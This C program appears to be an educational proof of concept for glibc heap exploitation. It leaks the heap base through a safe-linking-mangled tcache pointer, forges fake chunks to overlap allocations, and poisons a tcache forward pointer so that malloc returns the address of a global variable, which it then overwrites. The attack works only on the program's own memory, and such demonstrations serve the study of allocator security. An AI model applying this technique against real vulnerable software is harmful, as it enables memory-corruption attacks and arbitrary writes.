#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <assert.h>




#define DEMANGLE_ZERO_PTR(ptr) \
    (unsigned long long *) (ptr << 12)

// macros from malloc.c
#define PROTECT_PTR(pos, ptr) \
  ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))

typedef struct {
    size_t prev_size;
    size_t size;
    size_t *fd;
    size_t *bk;
} fake_chunk;

unsigned long long * global_ptr __attribute__ ((aligned (0x10))); // special alignment not to trigger "malloc align error"

int main() {
    unsigned long long *chunk_1, *chunk_2,  *chunk_3, *start_heap;
    fake_chunk * fk_chk;
    printf("Trying to guess the start of the [heap] region!\n");
    chunk_1 = malloc(10); // chunk size is 0x20
    free(chunk_1);
    start_heap = DEMANGLE_ZERO_PTR(*chunk_1);
    printf("Start of the heap is %p!\n", start_heap);
    chunk_1 = malloc(0x40);
    chunk_2 = malloc(0x40);

    fk_chk =  (fake_chunk * ) &chunk_1[2]; // generating first false chunk
    fk_chk->prev_size = 0uLL;
    fk_chk->size = 0x51;

    fk_chk = (fake_chunk *) ((unsigned long long *) fk_chk + (0x50 / sizeof(unsigned long long *))); // generating second false chunk to bypass checks
    fk_chk->prev_size = 0;
    fk_chk->size = 0x41;

    fk_chk = (fake_chunk *) ((unsigned long long *) fk_chk - (0x50 / sizeof(unsigned long long *))); // return to first fake chunk

    free(chunk_1);
    free(chunk_2);
    free((unsigned long long *)fk_chk + 2); // deallocate fk_chk

    chunk_3 = malloc(0x40); // our fake chunk
    chunk_3[6] =  (unsigned long long) PROTECT_PTR(start_heap, &global_ptr); // chunge value in fd of tcache chunk

    chunk_2 = malloc(0x40); // last ptr to [heap] segment
    chunk_1 = malloc(0x40); // ptr to global_ptr

    assert((void *) chunk_1 == (void *) &global_ptr);

    *chunk_1 = 0xcafebabecafebabeuLL;

    printf("The value of global_ptr is %p!\n", global_ptr);
    exit(0);
}